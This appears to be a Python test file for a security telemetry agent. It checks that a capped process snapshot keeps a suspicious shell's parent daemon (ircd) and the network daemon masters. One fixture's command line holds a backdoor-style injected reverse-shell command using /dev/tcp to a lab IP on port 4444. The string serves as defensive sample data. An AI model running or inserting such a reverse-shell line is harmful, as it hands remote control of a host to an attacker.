"""The 30-process TELEMETRY_RISK snapshot must keep a suspicious shell's parent and the network daemons.

KB2 (2026-12-15): ircd's backdoor shells were judged without their parent because ircd (a long-running
daemon, not a web server) was cut by the cap. Values are the lab host's.
"""
import importlib.util
import sys
from pathlib import Path

agent_dir = Path(__file__).resolve().parent
if str(agent_dir) not in sys.path:
    sys.path.insert(0, str(agent_dir))
spec = importlib.util.spec_from_file_location("agent", agent_dir / "agent.py")
agent = importlib.util.module_from_spec(spec)
sys.modules.setdefault("agent", agent)
spec.loader.exec_module(agent)


def proc(pid, ppid, name, exe="", cmdline="", suspicious=False):
    return {"pid": pid, "parent_pid": ppid, "name": name, "exe": exe or f"/usr/bin/{name}",
            "cmdline": cmdline or name, "is_suspicious": suspicious}


FILLER = [proc(100 + n, 1, f"svc{n}") for n in range(60)]      # ordinary processes listed first by psutil
IRCD = proc(1742, 1, "ircd", "/opt/unrealircd/Unreal3.2/src/ircd", "/opt/unrealircd/Unreal3.2/src/ircd")
SHELL = proc(4829, 1742, "sh", "/bin/dash", 'sh -c AB;bash -c "bash -i >& /dev/tcp/192.168.0.1/4444 0>&1"',
             suspicious=True)


def pids(procs):
    return [p["pid"] for p in procs]


def test_suspicious_shell_keeps_its_parent_right_after_it():
    kept = agent.get_process_list(FILLER + [SHELL, IRCD])
    assert len(kept) == 30 and pids(kept)[:2] == [4829, 1742]


def test_network_daemon_masters_are_kept_but_not_their_connection_children():
    sshd = proc(900, 1, "sshd", "/usr/sbin/sshd", "/usr/sbin/sshd -D")
    sessions = [proc(2000 + n, 900, "sshd", "/usr/sbin/sshd", "sshd: root [priv]") for n in range(40)]
    smbd = proc(950, 1, "smbd", "/usr/sbin/smbd", "/usr/sbin/smbd -D")
    smbd_child = proc(951, 950, "smbd", "/usr/sbin/smbd", "/usr/sbin/smbd -D")
    kept = pids(agent.get_process_list(FILLER + sessions + [sshd, smbd, smbd_child, IRCD]))
    assert {900, 950, 1742} <= set(kept)
    assert 951 not in kept[:3] and not any(2000 <= pid < 2040 for pid in kept[:3])


def test_without_suspicious_processes_the_order_and_cap_are_unchanged():
    web = proc(5000, 1, "apache2", "/usr/sbin/apache2", "/usr/sbin/apache2 -k start")
    kept = agent.get_process_list(FILLER + [web])
    assert pids(kept)[0] == 5000 and pids(kept)[1:] == [p["pid"] for p in FILLER[:29]]
